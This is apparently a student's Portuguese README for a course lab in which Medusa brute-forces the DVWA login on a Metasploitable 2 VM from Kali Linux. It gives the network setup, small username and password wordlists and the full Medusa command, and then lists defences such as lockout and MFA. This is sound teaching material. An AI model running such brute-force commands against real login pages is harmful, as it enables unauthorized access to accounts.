# Brute-Force-com-medusa
## introdução
Esse projeto e um dos desafios proposto do curso de cibersegurança proposto pela DIO em parceria com o  Santander. ele pediu que fosse feito um ataque de força bruta em uma 
maquina vulneravel porém em um ambiente controlado. 

## Montando o ambiente. 
configurei o Virtual Box com o Kali linux como minha centra para atacar e o Metasploitable 2 como servidor vuneravel a ser atacado.
a rede foi configurada manualmente sendo o ponto de encontro delas a placa de rede da minha maquina.
- Kali Linux: Ficou no ```bash IP 192.168.10.1 ```
- Metasploitable 2: Ficou no ```bash IP 192.168.10.2 ```
  
## configuraçao e processo.
Ao configurar tudo no virtual box inicie ambas as maquinas.
primeiramente abri a Metasploitable 2, usei o comando abaixo para configurar o IP.
```bash
sudo ifconfig eth0 192.168.10.2 netmask 255.255.255.0 up
```
No kali linux usei para adicionar o IP na maquina.
```bash
sudo ip link set eth0 up sudo ip addr add 192.168.10.1/24 dev eth0 ip a
``` 
usei para sincronizar com a maquina que iria atacar.
```bash
ping -c 3 192.168.10.2
```
## Processo de FORÇA BRUTA 
Primeiro defini quais seriam as metricas que ele usaria de usuario 
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
depois defini a metrica para  a senha
```bash
echo -e "123456\nmsfadmin\nadmin\nroot" > pass.txt
```
depois disso fiz o ataque com a medusa com o comando 
```bash
medusa -h 192.168.10.2 -U users.txt -P pass.txt -M http -m PAGE: '/dvwa/login.php'/FORM:'username=^USER^&password=^PASS^&Login=login'/-m:'FAIL=Login failed' -t 6
```
depois testo a senha especialmente a primeira que der certo e entro no servidor.

## MEDIDA DE PREVENÇÃO
-Criar senhas fortes (caracteres especiais, letras maiusculas, numeros).
-aultenticação multifatores.
-bloquei temporarios por varias tentativas.
-monitoramento de acessos.

## Dificuldades 
tive dificuldade em sincronizar as duas maquinas por que mesmo colocando como hostdy ela nao estavam ficando no mesmo sistema, tive que criar uma conexão interna para elas ]
poderem se achar e dar continuidade nas atividades

## **CONCLUSÃO**
Com essas aulas aprendi que muita das vezes nso deixamos muito a desejar na nossas senhar e pode seer algo perigoso.
O lab mostrou na prática como ataques de brute force funcionam e porque medidas simples como lockout e senhas fortes fazem diferença.

## REFERENCIAS
- Kali Linux
- Medusa
- DVWA
- Nmap
- Documentação do GitHub
